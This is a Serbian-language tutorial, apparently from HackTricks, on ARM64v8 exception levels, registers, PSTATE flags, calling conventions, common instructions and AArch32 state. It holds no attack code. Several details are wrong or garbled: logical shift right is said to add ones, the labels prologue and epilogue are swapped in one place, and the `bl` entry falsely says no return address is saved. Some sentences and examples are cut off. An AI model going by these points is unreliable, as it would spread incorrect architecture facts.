# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Uvod u ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Nivoi izuzetaka - EL (ARM64v8)**

U arhitekturi Armv8, nivoi izuzetaka (EL) određuju privilegije i izvršno okruženje. Arhitektura definiše četiri nivoa, od EL0 do EL3, mada konkretan sistem ne mora da koristi svaki nivo na način opisan u opštem primeru. <sup>[[5]](#references)</sup>

1. **EL0 - Korisnički režim**:
   - Ovo je nivo s najmanje privilegija i koristi se za izvršavanje uobičajenog koda aplikacija.
   - Aplikacije koje rade na EL0 izolovane su jedna od druge i od sistemskog softvera, što povećava bezbednost i stabilnost.
2. **EL1 - Režim jezgra operativnog sistema**:
   - Većina jezgara operativnih sistema radi na ovom nivou.
   - EL1 ima više privilegija od EL0 i može da pristupa sistemskim resursima, ali uz određena ograničenja radi očuvanja integriteta sistema. Sa EL0 na EL1 prelazi se instrukcijom SVC.
3. **EL2 - Režim hipervizora**:
   - Ovaj nivo se koristi za virtuelizaciju. Hipervizor koji radi na EL2 može da upravlja većim brojem operativnih sistema (svaki u svom EL1) koji rade na istom fizičkom hardveru.
   - EL2 pruža mogućnosti za izolaciju i kontrolu virtuelizovanih okruženja.
   - Zato aplikacije za virtuelne mašine, kao što je Parallels, mogu da koriste `hypervisor.framework` za interakciju sa EL2 i pokretanje virtuelnih mašina bez potrebe za proširenjima jezgra.
   - Za prelazak sa EL1 na EL2 koristi se instrukcija `HVC`.
4. **EL3 - Režim bezbednosnog monitora**:
   - Ovo je nivo s najviše privilegija i često se koristi za bezbedno pokretanje sistema i pouzdana izvršna okruženja.
   - EL3 može da upravlja pristupom između bezbednih i nebezbednih stanja i da ga kontroliše (na primer, pri bezbednom pokretanju sistema ili radu pouzdanog operativnog sistema).
   - Softver zahteva prelazak u bezbednosni monitor pomoću instrukcije `SMC` (Secure Monitor Call) kada je taj interfejs implementiran.
   - Stariji materijali o bezbednosti Apple uređaja često su razmatrali **Kernel Patch Protection (KPP)** zajedno sa sprovođenjem zaštite na privilegovanom nivou monitora. To je koristan istorijski kontekst, ali uopštene tvrdnje da Apple više ne koristi EL3 ili da svaka Apple platforma implementira KPP na EL3 ne važe nužno za sve generacije. Aktuelna Apple dokumentacija umesto toga opisuje zaštite kao što su Kernel Integrity Protection, System Coprocessor Integrity Protection, SPTM i TXM; proverite SoC i verziju operativnog sistema koji se analiziraju. <sup>[[6]](#references)</sup>

Upotreba ovih nivoa omogućava strukturiran i bezbedan način upravljanja različitim delovima sistema, od korisničkih aplikacija do sistemskog softvera s najviše privilegija. ARMv8 pristup nivoima privilegija pomaže da se različite komponente sistema delotvorno izoluju, čime se povećavaju bezbednost i robusnost sistema.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Registri (ARM64v8)**

ARM64 ima **31 registar opšte namene**, označenih od `x0` do `x30`. Svaki može da čuva **64-bitnu** (8-bajtnu) vrednost. Za 32-bitne operacije, istim registrima se pristupa pod oznakama od `w0` do `w30`. <sup>[[5]](#references)</sup>

1. **`x0`** do **`x7`** - Obično se koriste kao pomoćni registri i za prosleđivanje parametara potprogramima.
   - **`x0`** takođe sadrži povratne podatke funkcije
2. **`x8`** - U Linux kernelu, `x8` se koristi kao broj sistemskog poziva za instrukciju `svc`. **U macOS-u se za to koristi x16!**
3. **`x9`** do **`x15`** - Dodatni privremeni registri, koji se često koriste za lokalne promenljive.
4. **`x16`** i **`x17`** - **Registri za pozive unutar procedure**. Privremeni registri za neposredne vrednosti. Koriste se i za indirektne pozive funkcija i PLT (Procedure Linkage Table) stubove.
   - **`x16`** se koristi kao **broj sistemskog poziva** za instrukciju **`svc`** u **macOS-u**.
5. **`x18`** - **Platformski registar**. Može se koristiti kao registar opšte namene, ali je na nekim platformama rezervisan za namene specifične za platformu: kao pokazivač na blok okruženja tekuće niti u Windows-u ili na **strukturu zadatka koji se trenutno izvršava u Linux kernelu**.
6. **`x19`** do **`x28`** - Ovo su registri čije vrednosti pozvana funkcija mora da sačuva. Funkcija mora da sačuva vrednosti ovih registara za svog pozivaoca, pa se one smeštaju na stek i vraćaju pre povratka pozivaocu.
7. **`x29`** - **Pokazivač okvira steka** koji služi za praćenje okvira steka. Kada se zbog poziva funkcije napravi novi okvir steka, registar **`x29`** se **smešta na stek**, a adresa **novog** pokazivača okvira (adresa **`sp`**) **čuva se u ovom registru**.
   - Ovaj registar može da se koristi i kao **registar opšte namene**, mada se obično koristi kao referenca na **lokalne promenljive**.
8. **`x30`** ili **`lr`**- **Registar veze** . Sadrži **povratnu adresu** kada se izvrši instrukcija `BL` (grananje sa vezom) ili `BLR` (grananje sa vezom na registar), tako što se u njega smešta vrednost **`pc`**.
   - Može da se koristi i kao bilo koji drugi registar.
   - Ako će trenutna funkcija pozvati novu funkciju i time prepisati `lr`, sačuvaće ga na steku na početku; to je epilog (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> Sačuvaj `fp` i `lr`, napravi prostor i preuzmi novi `fp`), a vratiće ga na kraju; to je prolog (`ldp x29, x30, [sp], #48; ret` -> Vrati `fp` i `lr` i izvrši povratak).
9. **`sp`** - **Pokazivač steka**, koji služi za praćenje vrha steka.
   - vrednost **`sp`** uvek treba da bude poravnata najmanje na granicu **četvorostruke reči**, inače može doći do izuzetka zbog **poravnanja**.
10. **`pc`** - **Programski brojač**, koji pokazuje na sledeću instrukciju. Ovaj registar može da se ažurira samo generisanjem izuzetaka, povratkom iz izuzetaka i grananjem. Jedine obične instrukcije koje mogu da čitaju ovaj registar jesu instrukcije grananja sa vezom (BL, BLR), koje čuvaju adresu **`pc`** u registru **`lr`** (registar veze).
11. **`xzr`** - **Nulti registar**. U svom **32**-bitnom obliku registra naziva se i **`wzr`**. Može se koristiti za jednostavno dobijanje vrednosti nula (česta operacija) ili za poređenja pomoću instrukcije **`subs`**, kao u primeru **`subs XZR, Xn, #10`**, pri čemu se dobijeni podaci ne čuvaju nigde (već u **`xzr`**).

Registri **`Wn`** su **32-bitna** verzija registra **`Xn`**.

> [!TIP]
> Registri od X0 do X18 su volatilni, što znači da njihove vrednosti mogu da se promene usled poziva funkcija i prekida. Međutim, registri od X19 do X28 nisu volatilni, što znači da njihove vrednosti moraju da se sačuvaju između poziva funkcija („callee saved“).

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>SIMD registri i registri za brojeve sa pokretnim zarezom

Pored toga, postoje još **32 registra dužine 128 bita** koji mogu da se koriste u optimizovanim operacijama nad više podataka jednom instrukcijom (SIMD) i za aritmetičke operacije nad brojevima sa pokretnim zarezom. Zovu se registri Vn, mada mogu da rade i sa vrednostima od **64** bita, **32** bita, **16** bita i **8** bita; tada se zovu **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** i **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Sistemski registri

**Postoje stotine sistemskih registara**, koji se nazivaju i registrima posebne namene (SPR) i koriste se za **praćenje** i **kontrolu** ponašanja **procesora**.\
Mogu se čitati ili podešavati samo pomoću namenskih specijalnih instrukcija **`mrs`** i **`msr`**.

Na specijalne registre **`TPIDR_EL0`** i **`TPIDDR_EL0`** često se nailazi pri reverznom inženjeringu. Sufiks `EL0` označava **minimalni nivo izuzetka** sa kog se registru može pristupiti (u ovom slučaju, EL0 je uobičajeni nivo izuzetka, odnosno privilegija, na kom se izvršavaju obični programi).\
Često se koriste za čuvanje **bazne adrese memorijske oblasti lokalnog skladišta niti**. Obično programi koji rade na nivou EL0 mogu da čitaju prvi registar i upisuju u njega, dok drugi može da se čita sa nivoa EL0, a upisuje sa nivoa EL1 (na primer, iz kernela).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** sadrži polja stanja procesora. Kada nastupi izuzetak, relevantno stanje se čuva u **`SPSR_ELx`**, pri čemu `x` označava nivo izuzetka koji obrađuje izuzetak, kako bi stanje moglo da se obnovi pri povratku.\
Ovo su dostupna polja:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Uslovne zastavice **`N`**, **`Z`**, **`C`** i **`V`**:
  - **`N`** znači da je operacija dala negativan rezultat
  - **`Z`** znači da je operacija dala nulu
  - **`C`** znači da je pri operaciji došlo do prenosa
  - **`V`** znači da je operacija dovela do prekoračenja opsega pri računanju sa predznakom:
    - Zbir dva pozitivna broja daje negativan rezultat.
    - Zbir dva negativna broja daje pozitivan rezultat.
    - Pri oduzimanju, kada se veliki negativan broj oduzme od manjeg pozitivnog broja (ili obrnuto), a rezultat ne može da se predstavi u opsegu zadate širine u bitovima.
    - Procesor, naravno, ne zna da li se operacija izvodi nad brojevima sa predznakom, pa će tokom operacija proveriti C i V i označiti da li je došlo do prenosa, u zavisnosti od toga da li se brojevi tumače kao brojevi sa predznakom ili bez njega.

> [!WARNING]
> Ne ažuriraju sve instrukcije ove zastavice. Neke, kao što su **`CMP`** ili **`TST`**, to rade, a rade to i druge koje imaju sufiks s, kao što je **`ADDS`**.

- Zastavica za trenutnu **širinu registra (`nRW`)**: Ako zastavica ima vrednost 0, program će nakon nastavka raditi u izvršnom stanju AArch64.
- Trenutni **nivo izuzetka** (**`EL`**): Običan program koji radi u EL0 imaće vrednost 0
- Zastavica za **izvršavanje korak po korak** (**`SS`**): Debuggeri je koriste za izvršavanje korak po korak tako što, putem izuzetka, postavljaju zastavicu SS na 1 unutar **`SPSR_ELx`**. Program će izvršiti jedan korak i izazvati izuzetak za izvršavanje korak po korak.
- Zastavica stanja **nedozvoljenog izuzetka** (**`IL`**): Koristi se da označi kada privilegovani softver izvrši nevažeći prelaz između nivoa izuzetka; ova zastavica se postavlja na 1, a procesor pokreće izuzetak nedozvoljenog stanja.
- Zastavice **`DAIF`**: Ove zastavice omogućavaju privilegovanom programu da selektivno maskira određene spoljne izuzetke.
  - Ako je **`A`** jednako 1, to znači da će biti pokrenuti **asinhroni prekidi**. Zastavica **`I`** konfiguriše reagovanje na spoljne hardverske **zahteve za prekid** (IRQ). A F se odnosi na **zahteve za brzi prekid** (FIR).
- Zastavice za **izbor pokazivača steka** (**`SPS`**): Privilegovani programi koji rade u EL1 ili na višem nivou mogu da prelaze sa korišćenja sopstvenog registra pokazivača steka na onaj iz korisničkog režima i obrnuto (npr. između `SP_EL1` i `EL0`). Ovo prebacivanje se obavlja upisivanjem u specijalni registar **`SPSel`**. To nije moguće iz EL0.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Konvencija pozivanja (ARM64v8)**

Konvencija pozivanja za ARM64 određuje da se **prvih osam parametara** funkcije prosleđuje u registrima **od `x0` do `x7`**. **Dodatni** parametri prosleđuju se preko **steka**. **Povratna** vrednost vraća se u registru **`x0`**, a takođe i u **`x1`** **ako ima 128 bitova**. Registri **od `x19`** do **`x30`** i **`sp`** moraju se **sačuvati** tokom poziva funkcija.

Kada čitate funkciju u asembleru, potražite **prolog i epilog funkcije**. **Prolog** obično podrazumeva **čuvanje pokazivača okvira (`x29`)**, **postavljanje** novog **pokazivača okvira** i d**odeljivanje prostora na steku**. **Epilog** obično podrazumeva **vraćanje sačuvanog pokazivača okvira** i **povratak** iz funkcije.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Konvencija pozivanja u Swiftu

Swift ima sopstvenu **konvenciju pozivanja**, koja se može pronaći na [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Uobičajene instrukcije (ARM64v8)**

ARM64 instrukcije uglavnom imaju **format `opcode dst, src1, src2`**, gde je **`opcode`** **operacija** koja se izvršava (kao što su `add`, `sub`, `mov` itd.), **`dst`** je **odredišni** registar u koji se smešta rezultat, a **`src1`** i **`src2`** su **izvorni** registri. Umesto izvornih registara mogu se koristiti i neposredne vrednosti.

- **`mov`**: **Premestite** vrednost iz jednog **registra** u drugi.
  - Primer: `mov x0, x1` — Ovim se vrednost iz `x1` premešta u `x0`.
- **`ldr`**: **Učitajte** vrednost iz **memorije** u **registar**.
  - Primer: `ldr x0, [x1]` — Ovim se vrednost sa memorijske lokacije na koju pokazuje `x1` učitava u `x0`.
  - **Režim sa pomerajem**: Navodi se pomeraj koji utiče na početni pokazivač, na primer:
    - `ldr x2, [x1, #8]`, ovim se u x2 učitava vrednost sa adrese x1 + 8
    - `ldr x2, [x0, x1, lsl #2]`, ovim se u x2 učitava objekat iz niza x0, sa pozicije x1 (indeks) \* 4
  - **Režim sa predindeksiranjem**: Ovim se obavljaju izračunavanja nad početnom adresom, dobija se rezultat, a nova početna adresa se ujedno upisuje na mesto prethodne.
    - `ldr x2, [x1, #8]!`, ovim se `x1 + 8` učitava u `x2`, a u x1 se upisuje rezultat izraza `x1 + 8`
    - `str lr, [sp, #-4]!`, čuva se registar veze u sp i ažurira registar sp
  - **Režim sa postindeksiranjem**: Sličan je prethodnom, ali se prvo pristupa memorijskoj adresi, a zatim se pomeraj izračunava i upisuje.
    - `ldr x0, [x1], #8`, `x1` se učitava u `x0`, a x1 se ažurira vrednošću `x1 + 8`
  - **Adresiranje relativno u odnosu na PC**: U ovom slučaju adresa sa koje se učitava izračunava se u odnosu na registar PC
    - `ldr x1, =_start`, ovim se u x1 učitava adresa na kojoj počinje simbol `_start`, izračunata u odnosu na trenutni PC.
- **`str`**: **Upišite** vrednost iz **registra** u **memoriju**.
  - Primer: `str x0, [x1]` — Ovim se vrednost iz `x0` upisuje na memorijsku lokaciju na koju pokazuje `x1`.
- **`ldp`**: **Učitavanje para registara**. Ova instrukcija **učitava dva registra** sa **uzastopnih memorijskih** lokacija. Memorijska adresa se obično formira dodavanjem pomeraja vrednosti u drugom registru.
  - Primer: `ldp x0, x1, [x2]` — Ovim se `x0` i `x1` učitavaju sa memorijskih lokacija na adresama `x2` i `x2 + 8`, redom.
- **`stp`**: **Upisivanje para registara**. Ova instrukcija **upisuje dva registra** na **uzastopne memorijske** lokacije. Memorijska adresa se obično formira dodavanjem pomeraja vrednosti u drugom registru.
  - Primer: `stp x0, x1, [sp]` — Ovim se `x0` i `x1` upisuju na memorijske lokacije na adresama `sp` i `sp + 8`, redom.
  - `stp x0, x1, [sp, #16]!` — Ovim se `x0` i `x1` upisuju na memorijske lokacije na adresama `sp+16` i `sp + 24`, redom, a `sp` se ažurira vrednošću `sp+16`.
- **`add`**: **Sabira** vrednosti dva registra i čuva rezultat u registru.
  - Sintaksa: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Odredište
    - Xn2 -> Operand 1
    - Xn3 | #imm -> Operand 2 (registar ili neposredna vrednost)
    - \[shift #N | RRX] -> Obavlja pomeranje ili poziva RRX
  - Primer: `add x0, x1, x2` — Ovim se sabiraju vrednosti iz `x1` i `x2`, a rezultat se čuva u `x0`.
  - `add x5, x5, #1, lsl #12` — Ovo je jednako 4096 (jedinica pomerena 12 puta) -> 1 0000 0000 0000 0000
  - **`adds`** Ovim se izvršava `add` i ažuriraju zastavice
- **`sub`**: **Oduzima** vrednosti dva registra i čuva rezultat u registru.
  - Pogledajte **`add`** **sintaksu**.
  - Primer: `sub x0, x1, x2` — Ovim se vrednost iz `x2` oduzima od `x1`, a rezultat se čuva u `x0`.
  - **`subs`** Ovo je slično instrukciji sub, ali ažurira zastavicu
- **`mul`**: **Množi** vrednosti **dva registra** i čuva rezultat u registru.
  - Primer: `mul x0, x1, x2` — Ovim se množe vrednosti iz `x1` i `x2`, a rezultat se čuva u `x0`.
- **`div`**: **Deli** vrednost jednog registra vrednošću drugog i čuva rezultat u registru.
  - Primer: `div x0, x1, x2` — Ovim se vrednost iz `x1` deli vrednošću iz `x2`, a rezultat se čuva u `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Logičko pomeranje ulevo**: Dodaju se nule na kraj, a ostali bitovi se pomeraju unapred (množenje brojem 2 n puta)
  - **Logičko pomeranje udesno**: Dodaju se jedinice na početak, a ostali bitovi se pomeraju unazad (deljenje brojem 2 n puta za neoznačene vrednosti)
  - **Aritmetičko pomeranje udesno**: Kao **`lsr`**, ali ako je najznačajniji bit 1, umesto nula **dodaju se jedinice** (deljenje brojem 2 n puta za označene vrednosti)
  - **Rotacija udesno**: Kao **`lsr`**, ali se ono što se ukloni zdesna dodaje sleva
  - **Rotacija udesno sa proširenjem**: Kao **`ror`**, ali sa zastavicom prenosa kao „najznačajnijim bitom“. Tako se zastavica prenosa premešta u bit 31, a uklonjeni bit u zastavicu prenosa.
- **`bfm`**: **Premeštanje bitnog polja**; ove operacije **kopiraju bitove `0...n`** iz vrednosti i postavljaju ih na pozicije **`m..m+n`**. **`#s`** određuje poziciju **krajnjeg levog bita**, a **`#r`** određuje **iznos rotacije udesno**.
  - Premeštanje bitnog polja: `BFM Xd, Xn, #r`
  - Premeštanje označenog bitnog polja: `SBFM Xd, Xn, #r, #s`
  - Premeštanje neoznačenog bitnog polja: `UBFM Xd, Xn, #r, #s`
- **Izdvajanje i umetanje bitnog polja:** Kopira bitno polje iz jednog registra u drugi registar.
  - **`BFI X1, X2, #3, #4`** Umeće 4 bita iz X2 počev od 3. bita u X1
  - **`BFXIL X1, X2, #3, #4`** Izdvaja četiri bita počev od 3. bita u X2 i kopira ih u X1
  - **`SBFIZ X1, X2, #3, #4`** Proširuje znak 4 bita iz X2 i umeće ih u X1 počev od pozicije bita 3, uz postavljanje bitova zdesna na nulu
  - **`SBFX X1, X2, #3, #4`** Izdvaja 4 bita počev od bita 3 u X2, proširuje njihov znak i smešta rezultat u X1
  - **`UBFIZ X1, X2, #3, #4`** Proširuje 4 bita iz X2 nulama i umeće ih u X1 počev od pozicije bita 3, uz postavljanje bitova zdesna na nulu
  - **`UBFX X1, X2, #3, #4`** Izdvaja 4 bita počev od bita 3 u X2 i smešta rezultat proširen nulama u X1.
- **Proširenje znaka na X:** Proširuje znak vrednosti (ili samo dodaje nule u neoznačenoj verziji) da bi nad njom mogle da se obavljaju operacije:
  - **`SXTB X1, W2`** Proširuje znak jednog bajta **iz W2 u X1** (`W2` je polovina od `X2`) tako da se popune 64 bita
  - **`SXTH X1, W2`** Proširuje znak 16-bitnog broja **iz W2 u X1** tako da se popune 64 bita
  - **`SXTW X1, W2`** Proširuje znak jednog bajta **iz W2 u X1** tako da se popune 64 bita
  - **`UXTB X1, W2`** Dodaje nule (neoznačeno proširenje) jednom bajtu **iz W2 u X1** tako da se popune 64 bita
- **`extr`:** Izdvaja bitove iz navedenog **para spojenih registara**.
  - Primer: `EXTR W3, W2, W1, #3` Ovim se **spajaju W1+W2**, uzimaju se bitovi **od bita 3 u W2 do bita 3 u W1**, a rezultat se čuva u W3.
- **`cmp`**: **Poredi** dva registra i postavlja zastavice uslova. To je **alias za `subs`** kod kojeg je odredišni registar postavljen na nulti registar. Korisno je za proveru da li važi `m == n`.
  - Podržava **istu sintaksu kao `subs`**
  - Primer: `cmp x0, x1` — Ovim se porede vrednosti iz `x0` i `x1` i u skladu s tim postavljaju zastavice uslova.
- **`cmn`**: **Poredi negativni** operand. U ovom slučaju to je **alias za `adds`** i podržava istu sintaksu. Korisno je za proveru da li važi `m == -n`.
- **`ccmp`**: Uslovno poređenje; to je poređenje koje se obavlja samo ako je prethodno poređenje bilo tačno i koje posebno postavlja nzcv bitove.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> ako x1 != x2 i x3 < x4, skoči na func
    - Razlog je to što će se **`ccmp`** izvršiti samo ako je **prethodni `cmp` bio `NE`**; ako nije, bitovi `nzcv` biće postavljeni na 0 (što neće zadovoljiti uslov poređenja `blt`).
    - Ovo može da se koristi i kao `ccmn` (isto, ali negativno, kao `cmp` naspram `cmn`).
- **`tst`**: Proverava da li su odgovarajući bitovi obe vrednosti u poređenju jednaki 1 (radi kao ANDS, ali nigde ne čuva rezultat). Korisno je za proveru da li je bilo koji bit registra naznačen zadatom vrednošću jednak 1.
  - Primer: `tst X1, #7` Proverava da li je bilo koji od poslednja 3 bita u X1 jednak 1
- **`teq`**: XOR operacija čiji se rezultat odbacuje
- **`b`**: Bezuslovni skok
  - Primer: `b myFunction`
  - Imajte na umu da se ovim u registar veze neće upisati povratna adresa (nije pogodno za pozive potprograma koji treba da se vrate)
- **`bl`**: **Skok** sa vezom, koristi se za **pozivanje** **potprograma**. Čuva **povratnu adresu u `x30`**.
  - Primer: `bl myFunction` — Ovim se poziva funkcija `myFunction`, a povratna adresa čuva u `x30`.
  - Imajte na umu da se ovim u registar veze neće upisati povratna adresa (nije pogodno za pozive potprograma koji treba da se vrate)
- **`blr`**: **Skok** sa vezom na adresu iz registra, koristi se za **pozivanje** **potprograma** čije je odredište **navedeno** u **registru**. Čuva povratnu adresu u `x30`. (Ovo je
  - Primer: `blr x1` — Ovim se poziva funkcija čija se adresa nalazi u `x1`, a povratna adresa čuva u `x30`.
- **`ret`**: **Povratak** iz **potprograma**, obično pomoću adrese u **`x30`**.
  - Primer: `ret` — Ovim se izvršavanje vraća iz trenutnog potprograma pomoću povratne adrese u `x30`.
- **`b.<cond>`**: Uslovni skokovi
  - **`b.eq`**: **Skok ako su vrednosti jednake**, na osnovu prethodne instrukcije `cmp`.
    - Primer: `b.eq label` — Ako je prethodna instrukcija `cmp` utvrdila da su dve vrednosti jednake, ovim se skače na `label`.
  - **`b.ne`**: **Skok ako vrednosti nisu jednake**. Ova instrukcija proverava zastavice uslova (koje je postavila prethodna instrukcija poređenja) i, ako poređene vrednosti nisu jednake, skače na oznaku ili adresu.
    - Primer: Posle instrukcije `cmp x0, x1`, `b.ne label` — Ako vrednosti u `x0` i `x1` nisu bile jednake, ovim se skače na `label`.
- **`cbz`**: **Poređenje i skok ako je vrednost nula**. Ova instrukcija poredi registar sa nulom i, ako su jednaki, skače na oznaku ili adresu.
  - Primer: `cbz x0, label` — Ako je vrednost u `x0` nula, ovim se skače na `label`.
- **`cbnz`**: **Poređenje i skok ako vrednost nije nula**. Ova instrukcija poredi registar sa nulom i, ako nisu jednaki, skače na oznaku ili adresu.
  - Primer: `cbnz x0, label` — Ako vrednost u `x0` nije nula, ovim se skače na `label`.
- **`tbnz`**: Provera bita i skok ako nije nula
  - Primer: `tbnz x0, #8, label`
- **`tbz`**: Provera bita i skok ako je nula
  - Primer: `tbz x0, #8, label`
- **Operacije uslovnog odabira**: To su operacije čije ponašanje zavisi od bitova uslova.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Ako je uslov tačan, X0 = X1; ako nije, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Ako je uslov tačan, Xd = Xn; ako nije, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Ako je uslov tačan, Xd = Xn + 1; ako nije, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Ako je uslov tačan, Xd = Xn; ako nije, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Ako je uslov tačan, Xd = NOT(Xn); ako nije, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Ako je uslov tačan, Xd = Xn; ako nije, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Ako je uslov tačan, Xd = - Xn; ako nije, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Ako je uslov tačan, Xd = 1; ako nije, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Ako je uslov tačan, Xd = \<sve jedinice>; ako nije, Xd = 0
- **`adrp`**: Izračunava **adresu stranice simbola** i čuva je u registru.
  - Primer: `adrp x0, symbol` — Ovim se izračunava adresa stranice simbola `symbol` i čuva u `x0`.
- **`ldrsw`**: **Učitava** označenu **32-bitnu** vrednost iz memorije i **proširuje njen znak na 64** bita. Koristi se za uobičajene slučajeve instrukcije SWITCH.
  - Primer: `ldrsw x0, [x1]` — Ovim se označena 32-bitna vrednost učitava sa memorijske lokacije na koju pokazuje `x1`, njen znak se proširuje na 64 bita, a rezultat čuva u `x0`.
- **`stur`**: **Upisuje vrednost registra na memorijsku lokaciju**, koristeći pomeraj u odnosu na drugi registar.
  - Primer: `stur x0, [x1, #4]` — Ovim se vrednost iz `x0` upisuje na memorijsku adresu koja je 4 bajta veća od adrese koja se trenutno nalazi u `x1`.
- **`svc`** : Izvršava **sistemski poziv**. Naziv znači „poziv supervizora“. Kada procesor izvrši ovu instrukciju, on **prelazi iz korisničkog režima u režim kernela** i skače na određenu lokaciju u memoriji na kojoj se nalazi kod za **obradu sistemskih poziva u kernelu**.

  - Primer:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Prolog funkcije**

1. **Sačuvajte registar veze i pokazivač okvira na steku**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Postavite novi pokazivač okvira**: `mov x29, sp` (postavlja novi pokazivač okvira za tekuću funkciju)
3. **Rezervišite prostor na steku za lokalne promenljive** (ako je potrebno): `sub sp, sp, <size>` (gde je `<size>` broj potrebnih bajtova)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epilog funkcije**

1. **Oslobodite prostor za lokalne promenljive (ako je bio rezervisan)**: `add sp, sp, <size>`
2. **Vratite registar povratne adrese i pokazivač okvira**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Povratak**: `ret` (vraća kontrolu pozivaocu koristeći adresu iz registra veze)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Uobičajene zaštite memorije na ARM-u

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>Stanje izvršavanja AARCH32

Armv8-A podržava izvršavanje 32-bitnih programa. **AArch32** može da radi sa jednim od **dva skupa instrukcija**: **`A32`** i **`T32`**, a između njih može da se prebacuje pomoću **`interworking`**.\
**Privilegovani** 64-bitni programi mogu da zakažu **izvršavanje 32-bitnih** programa tako što izvrše prelazak na niži nivo privilegija za obradu izuzetaka, na kojem se izvršava 32-bitni program.\
Imajte u vidu da se prelazak sa 64-bitnog na 32-bitni program odvija uz spuštanje na niži nivo privilegija za obradu izuzetaka (na primer, 64-bitni program na nivou EL1 pokreće program na nivou EL0). To se postiže tako što se **bit 4 specijalnog registra** **`SPSR_ELx`** postavi **na 1** kada je nit procesa `AArch32` spremna za izvršavanje, dok ostatak registra `SPSR_ELx` čuva **`AArch32`** CPSR programa. Zatim privilegovani proces poziva instrukciju **`ERET`**, pa procesor prelazi na **`AArch32`** i ulazi u A32 ili T32, u zavisnosti od CPSR-a.

**`interworking`** se odvija pomoću bitova J i T u CPSR-u. `J=0` i `T=0` označavaju **`A32`**, dok `J=0` i `T=1` označavaju **T32**. To se u osnovi svodi na postavljanje **najnižeg bita na 1** kako bi se označilo da je skup instrukcija T32.\
To se podešava tokom **instrukcija grananja između skupova instrukcija,** ali se može podesiti i direktno drugim instrukcijama kada je PC postavljen kao odredišni registar. Primer:

Još jedan primer:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Registri

Postoji 16 32-bitnih registara (r0-r15). **Od r0 do r14** mogu se koristiti za **bilo koju operaciju**, ali neki od njih su obično rezervisani:

- **`r15`**: Brojač programa (uvek). Sadrži adresu sledeće instrukcije. U A32, trenutna adresa + 8; u T32, trenutna adresa + 4.
- **`r11`**: Pokazivač okvira
- **`r12`**: Registar za pozive unutar procedure
- **`r13`**: Pokazivač steka (imajte u vidu da je stek uvek poravnat na 16 bajtova)
- **`r14`**: Registar povratne adrese

Pored toga, registri se čuvaju u **`banked registries`**. To su mesta na kojima se čuvaju vrednosti registara, što omogućava **brzo prebacivanje konteksta** pri obradi izuzetaka i privilegovanim operacijama, bez potrebe da se registri svaki put ručno čuvaju i vraćaju.\
To se postiže **čuvanjem stanja procesora iz `CPSR` u `SPSR`** režima procesora u koji se prelazi pri izuzetku. Pri povratku iz izuzetka, **`CPSR`** se vraća iz **`SPSR`**.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Registar trenutnog statusa programa

U AArch32, CPSR funkcioniše slično kao **`PSTATE`** u AArch64, a pri pojavi izuzetka čuva se i u **`SPSR_ELx`** kako bi se izvršavanje kasnije nastavilo:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Polja su podeljena u nekoliko grupa:

- Registar statusa aplikativnog programa (APSR): Aritmetičke zastavice, dostupne iz EL0
- Registri stanja izvršavanja: Ponašanje procesa (kojim upravlja operativni sistem).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Registar statusa aplikativnog programa (APSR)

- Zastavice **`N`**, **`Z`**, **`C`**, **`V`** (kao u AArch64)
- Zastavica **`Q`**: Postavlja se na 1 kad god tokom izvršavanja specijalizovane aritmetičke instrukcije sa zasićenjem dođe do **celobrojnog zasićenja**. Kada se postavi na **`1`**, zadržava tu vrednost dok se ručno ne postavi na 0. Pored toga, nijedna instrukcija ne proverava njenu vrednost implicitno; mora se pročitati ručno.
